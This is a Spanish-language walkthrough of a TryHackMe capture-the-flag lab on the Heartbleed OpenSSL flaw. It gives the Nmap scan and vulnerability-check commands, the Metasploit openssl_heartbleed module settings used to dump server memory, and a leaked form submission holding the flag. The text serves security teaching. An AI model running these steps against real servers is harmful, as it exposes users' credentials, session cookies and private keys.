# THM-HeartBleed
Explotación de Heartbleed (CVE-2014-0160)

## **Introducción y Resumen:**
En este laboratorio, exploramos una de las vulnerabilidades más críticas y mediáticas en la historia de la seguridad informática: Heartbleed. Este fallo, identificado como ```CVE-2014-0160```, no reside en el diseño del protocolo SSL/TLS, sino en una implementación defectuosa de la librería OpenSSL (versiones 1.0.1 a 1.0.1f).

El objetivo de este reto es demostrar cómo un atacante puede realizar un ```Buffer Over-read``` para extraer información sensible de la memoria RAM de un servidor web activo, comprometiendo datos privados sin dejar rastro en los logs de acceso tradicionales.

## Fase de Reconocimiento 
El primer paso fue identificar los servicios expuestos mediante un escaneo exhaustivo con Nmap:

```bash
nmap -p- -sV -sC -sS --open --min-rate 5000 10.82.74.44  -n -Pn -oN heartbleed_scan.txt
```
```
PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 22:29:69:78:72:ef:3d:53:70:77:ea:db:d4:a4:8f:25 (RSA)
|   256 3d:60:ae:c1:f5:21:84:d4:01:49:c3:0f:99:fc:e2:16 (ECDSA)
|_  256 29:a5:87:e7:29:76:51:1e:64:13:6c:c5:66:73:e7:ff (ED25519)
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100024  1          47697/tcp6  status
|   100024  1          48045/tcp   status
|   100024  1          51509/udp6  status
|_  100024  1          59512/udp   status
443/tcp   open  ssl/http nginx 1.15.7
|_ssl-date: TLS randomness does not represent time
|_http-title: What are you looking for?
| tls-nextprotoneg: 
|_  http/1.1
| ssl-cert: Subject: commonName=localhost/organizationName=TryHackMe/stateOrProvinceName=London/countryName=UK
| Not valid before: 2019-02-16T10:41:14
|_Not valid after:  2020-02-16T10:41:14
|_http-server-header: nginx/1.15.7
48045/tcp open  status   1 (RPC #100024
```

**Resultados clave:**
<br>
<br>
Puerto 443 (HTTPS): Identificado como el vector principal. El servidor corre Nginx 1.15.7, que utiliza una versión vulnerable de OpenSSL.
<br>
<br>
Certificado SSL: Emitido para localhost/TryHackMe, lo que confirma la configuración de un entorno de pruebas.
<br>
<br>
Para verificar la vulnerabilidad de forma específica, utilicé el motor de scripts de Nmap (NSE):

```bash
nmap -p443 --script ssl-heartbleed 10.82.74.44
```
<br>
<img width="808" height="285" alt="nmapvuln" src="https://github.com/user-attachments/assets/6a620813-fabd-44c0-b240-53946f5a8179" />
<br>

El script confirmó el estado VULNERABLE, indicando que el servidor respondía a peticiones maliciosas de Heartbeat.

## Análisis Técnico de la Vulnerabilidad
Heartbleed aprovecha una debilidad en la extensión Heartbeat de TLS. El protocolo permite que una parte envíe un payload de datos y reciba una copia exacta para confirmar que la conexión sigue viva.

El error técnico ocurre porque ```OpenSSL``` confía ciegamente en la variable de longitud enviada por el cliente. Si un atacante envía un paquete diciendo que su mensaje mide 64 KB pero solo envía 1 byte, el servidor copia ese byte y luego continúa copiando los siguientes 63,999 bytes de su propia memoria RAM para completar la respuesta. Esto permite leer "sobras" de memoria que contienen datos de otros hilos del servidor.

## Explotación (Exploitation Phase)
Para la extracción de datos, utilicé el framework Metasploit, específicamente el módulo auxiliar de escaneo:
<br>
<br>
<img width="1213" height="278" alt="meta" src="https://github.com/user-attachments/assets/8494c873-d94b-4ea8-be33-f403a2646b02" />
<br>

```bash
msfconsole
use auxiliary/scanner/ssl/openssl_heartbleed
set RHOSTS xxxxx
set LEAK_COUNT 3
set VERBOSE true
run
```
<br>
<img width="1023" height="154" alt="username" src="https://github.com/user-attachments/assets/6bbe5dc8-465b-48a8-b94a-2bfdae813071" />
<br>

## Resultados del Volcado de Memoria:
Al ejecutar el módulo, el sistema realizó varios volcados de la memoria RAM del proceso Nginx. Al analizar el tráfico en texto plano (ASCII), logré identificar una cadena de datos que correspondía a una petición POST enviada previamente por otro usuario:

Datos capturados:
```user_name=hacker101&user_email=haxor@haxor.com&user_message=THM{xxxxxx}```

La flag del reto, THM{xxxxx}, estaba almacenada en la memoria volátil del servidor junto con información de identificación personal (PII).

## Post-Explotación y Análisis de Impacto
Aunque en este escenario el objetivo era la obtención de la flag, en un entorno real el impacto sería devastador:
<br>
<br>
**Robo de Cookies de Sesión:** Permitiría el secuestro de cuentas (Session Hijacking).
<br>
<br>
**Extracción de Llaves Privadas:** Si se captura la clave privada del servidor, el atacante podría descifrar todo el tráfico capturado previamente (pasado) y futuro.
<br>
<br>
**Credenciales:** Los nombres de usuario y contraseñas enviados en formularios viajan por la RAM antes de ser cifrados o comparados con la base de datos.
<br>
<br>

Tecnologías utilizadas: OpenSSL, Nginx, Metasploit, Nmap, TLS/SSL.
